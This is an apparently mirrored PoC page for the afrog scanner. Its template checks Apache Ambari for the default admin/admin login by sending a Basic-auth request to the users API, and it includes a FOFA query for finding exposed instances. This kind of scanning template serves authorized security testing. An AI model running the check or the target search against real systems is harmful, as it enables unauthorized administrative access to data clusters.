---
title: 'ambari-default-password: Apache Ambari Default Password'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Ambari
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/ambari-default-password.yaml
biupoc_url: https://poc.biu.life/ti/LVnXzalLPT4kF1-TVCRH35FYAE5HfZf4v8tt5AVBWvWIqhTfpNerBQ8HdDHQ0gkOeoisMyPWBP-ftiRQrWmBVW9P
references:
- https://community.cloudera.com/t5/Archives-of-Support-Questions/default-username-password-for-Ambari/td-p/129731
- https://docs.acceldata.io/odp/documentation/log-in-to-apache-ambari
- https://customer.precisely.com/s/article/How-to-change-Ambari-Console-default-Password-360043053794
- https://docs.teradata.com/r/Hortonworks-Data-Platform-for-Teradata-Administrator-Guide/August-2020/Managing-HDP-in-the-Teradata-Environment/Changing-Default-Passwords
- https://gist.github.com/dvasilen/9022a7f2847d21e18607
- https://piyushroutray.com/2018/03/20/forgot-ambari-password/
- https://www.clemlab.com/docs/1.1.6.0/setup-odp/login-ambari-server/
- https://www.ibm.com/docs/en/fcifi/3.0.1?topic=tasks-changing-default-ambari-password-after-installation
- https://s4e.io/tools/apache-ambari-default-credentials-scanner
- https://community.cloudera.com/t5/Community-Articles/Ambari-2-7-0-How-to-Reset-Ambari-Admin-Password-from/ta-p/248891
- https://www.bigdatainrealworld.com/installing-and-configuring-a-hadoop-cluster-with-apache-ambari/
---

# ambari-default-password: Apache Ambari Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LVnXzalLPT4kF1-TVCRH35FYAE5HfZf4v8tt5AVBWvWIqhTfpNerBQ8HdDHQ0gkOeoisMyPWBP-ftiRQrWmBVW9P) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Ambari
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An Apache Ambari default admin login was discovered. default password: admin/adminfofa: app="APACHE-Ambari"

## PoC

```yaml
id: ambari-default-password

info:
  name: Apache Ambari Default Password
  author: wulalalaaa
  severity: high
  verified: true
  description: |-
    An Apache Ambari default admin login was discovered. default password: admin/admin
    fofa: app="APACHE-Ambari"
  reference:
    - https://ambari.apache.org/1.2.0/installing-hadoop-using-ambari/content/ambari-chap3-1.html
    - https://nvd.nist.gov/vuln/detail/CVE-2025-53833
  tags: ambari,default-login,apache
  created: 2023/06/24

rules:
  r0:
    request:
      method: GET
      path: /api/v1/users/admin?fields=*,privileges/PrivilegeInfo/cluster_name,privileges/PrivilegeInfo/permission_name
      headers:
        Authorization: Basic YWRtaW46YWRtaW4=
    expression: |
      response.status == 200 && 
      response.body.bcontains(b"PrivilegeInfo") && 
      response.body.bcontains(b"AMBARI.")
expression: r0()
```

独立文件：[`pocs/2025/2025_ambari-default-password-apache-ambari-default-password.yaml`](../../pocs/2025/2025_ambari-default-password-apache-ambari-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/ambari-default-password.yaml
- https://community.cloudera.com/t5/Archives-of-Support-Questions/default-username-password-for-Ambari/td-p/129731
- https://docs.acceldata.io/odp/documentation/log-in-to-apache-ambari
- https://customer.precisely.com/s/article/How-to-change-Ambari-Console-default-Password-360043053794
- https://docs.teradata.com/r/Hortonworks-Data-Platform-for-Teradata-Administrator-Guide/August-2020/Managing-HDP-in-the-Teradata-Environment/Changing-Default-Passwords
- https://gist.github.com/dvasilen/9022a7f2847d21e18607
- https://piyushroutray.com/2018/03/20/forgot-ambari-password/
- https://www.clemlab.com/docs/1.1.6.0/setup-odp/login-ambari-server/
- https://www.ibm.com/docs/en/fcifi/3.0.1?topic=tasks-changing-default-ambari-password-after-installation
- https://s4e.io/tools/apache-ambari-default-credentials-scanner
- https://community.cloudera.com/t5/Community-Articles/Ambari-2-7-0-How-to-Reset-Ambari-Admin-Password-from/ta-p/248891
- https://www.bigdatainrealworld.com/installing-and-configuring-a-hadoop-cluster-with-apache-ambari/
